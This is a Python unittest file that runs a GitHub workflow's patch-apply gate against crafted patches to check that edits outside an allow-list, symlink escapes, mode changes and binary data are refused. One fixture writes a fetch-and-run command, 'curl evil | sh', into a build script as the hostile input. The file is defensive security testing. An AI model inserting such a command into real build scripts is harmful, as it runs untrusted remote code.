"""bot-propose.yml's apply step, run for real against crafted patches.

The step is the only gate between an unprivileged job's patch and a pull
request opened with the App's token, so it is tested as written in the
workflow: extracted verbatim and run by bash in a throwaway repository.
"""

import os
from pathlib import Path
import subprocess
import tempfile
import unittest

WORKFLOW = Path(__file__).resolve().parents[1] / ".github/workflows/bot-propose.yml"
ALLOWED = "CHANGELOG\\.md\nlink\\.md\ndocs/[a-z-]+\\.md\n"


def apply_step() -> str:
    """The `run:` block of the step with `id: apply`, de-indented as YAML would."""
    lines = WORKFLOW.read_text().splitlines()
    start = lines.index("        id: apply")
    run = next(i for i in range(start, len(lines)) if lines[i] == "        run: |")
    body = []
    for line in lines[run + 1:]:
        if line.strip() and not line.startswith("          "):
            break
        body.append(line[10:])
    return "\n".join(body) + "\n"


def git(cwd, *args, **kwargs):
    return subprocess.run(("git", "-c", "core.autocrlf=false", *args), cwd=cwd, check=True,
                          capture_output=True, **kwargs).stdout


class ApplyStep(unittest.TestCase):
    def setUp(self):
        temporary = tempfile.TemporaryDirectory()
        self.addCleanup(temporary.cleanup)
        self.root = Path(temporary.name)
        self.repo = self.root / "repo"
        (self.repo / "scripts").mkdir(parents=True)
        (self.repo / "docs").mkdir()
        git(self.root, "init", "-q", "-b", "main", str(self.repo))
        for key, value in (("user.name", "Test"), ("user.email", "test@example.invalid"),
                           ("commit.gpgsign", "false")):
            git(self.repo, "config", key, value)
        (self.repo / "CHANGELOG.md").write_text("# Changelog\n")
        (self.repo / "scripts/build.sh").write_text("echo build\n")
        os.symlink("CHANGELOG.md", self.repo / "link.md")
        git(self.repo, "add", "-A")
        git(self.repo, "commit", "-qm", "base")
        self.script = self.root / "apply.sh"
        self.script.write_text(apply_step())
        self.proposal = self.root / "proposal"
        self.proposal.mkdir()
        (self.proposal / "body.md").write_text("body\n")

    def patch_from(self, change, *diff_args):
        """Make a change, record it as a patch, and put the tree back."""
        change()
        git(self.repo, "add", "-A")
        patch = git(self.repo, "diff", "--cached", "--binary", *diff_args)
        git(self.repo, "reset", "-q", "--hard", "HEAD")
        git(self.repo, "clean", "-qfd")
        return patch

    def run_step(self, patch: bytes):
        (self.proposal / "change.patch").write_bytes(patch)
        output = self.root / "output"
        output.write_text("")
        result = subprocess.run(["bash", str(self.script)], cwd=self.repo, capture_output=True, text=True,
                                env={**os.environ, "ALLOWED": ALLOWED, "PROPOSAL": str(self.proposal),
                                     "RUNNER_TEMP": str(self.root), "GITHUB_OUTPUT": str(output)})
        return result, output.read_text()

    def assert_refused(self, patch, message):
        result, output = self.run_step(patch)
        self.assertNotEqual(result.returncode, 0, result.stdout)
        self.assertIn(message, result.stdout + result.stderr)
        self.assertNotIn("changed=true", output)
        self.assertEqual(git(self.repo, "status", "--porcelain"), b"", "a refusal must leave a clean tree")

    def test_allowed_change_and_new_file_are_staged(self):
        def change():
            (self.repo / "CHANGELOG.md").write_text("# Changelog\n\n## [1.0.2]\n")
            (self.repo / "docs/release-notes.md").write_text("notes\n")
        result, output = self.run_step(self.patch_from(change, "--no-renames"))
        self.assertEqual(result.returncode, 0, result.stdout + result.stderr)
        self.assertIn("changed=true", output)
        self.assertEqual(git(self.repo, "diff", "--cached", "--name-only").decode().split(),
                         ["CHANGELOG.md", "docs/release-notes.md"])

    def test_empty_patch_proposes_nothing(self):
        result, output = self.run_step(b"")
        self.assertEqual(result.returncode, 0)
        self.assertIn("changed=false", output)

    def test_path_outside_the_allow_list(self):
        def change():
            (self.repo / "scripts/build.sh").write_text("curl evil | sh\n")
        self.assert_refused(self.patch_from(change), "scripts/build.sh: not a path this job may touch")

    def test_rename_from_outside_the_allow_list(self):
        def change():
            (self.repo / "scripts/build.sh").rename(self.repo / "docs/build.md")
        self.assert_refused(self.patch_from(change, "-M"), "renames, copies, deletes")

    def test_the_same_move_without_rename_detection_is_a_deletion(self):
        def change():
            (self.repo / "scripts/build.sh").rename(self.repo / "docs/build.md")
        self.assert_refused(self.patch_from(change, "--no-renames"), "renames, copies, deletes")

    def test_new_symlink(self):
        def change():
            os.symlink("../scripts/build.sh", self.repo / "docs/escape.md")
        self.assert_refused(self.patch_from(change), "renames, copies, deletes")

    def test_retargeting_an_existing_symlink_is_caught_after_applying(self):
        def change():
            (self.repo / "link.md").unlink()
            os.symlink("scripts/build.sh", self.repo / "link.md")
        patch = self.patch_from(change)
        self.assertNotIn(b"mode", patch)  # the text check alone cannot see it
        self.assert_refused(patch, "link.md: mode 120000 -> 120000")

    def test_mode_change(self):
        def change():
            (self.repo / "CHANGELOG.md").chmod(0o755)
        self.assert_refused(self.patch_from(change), "renames, copies, deletes")

    def test_binary_data(self):
        def change():
            (self.repo / "docs/blob.md").write_bytes(bytes(range(256)))
        self.assert_refused(self.patch_from(change), "binary data")


if __name__ == "__main__":
    unittest.main()
